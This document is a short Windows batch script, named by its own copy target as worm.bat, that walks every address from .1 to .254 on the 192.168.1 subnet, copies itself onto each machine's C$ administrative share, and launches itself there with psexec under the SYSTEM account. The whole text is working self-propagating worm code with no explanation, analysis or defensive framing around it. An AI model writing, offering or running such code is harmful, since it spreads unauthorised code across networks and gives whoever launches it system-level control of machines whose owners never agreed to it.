@echo off
for /f "tokens=1-3 delims=." %%a in ("192.168.1.1") do (
    for /l %%d in (1,1,254) do (
        copy %0 \\%%a.%%b.%%c.%%d\C$\Windows\Temp\worm.bat
        psexec \\%%a.%%b.%%c.%%d -s C:\Windows\Temp\worm.bat
    )
)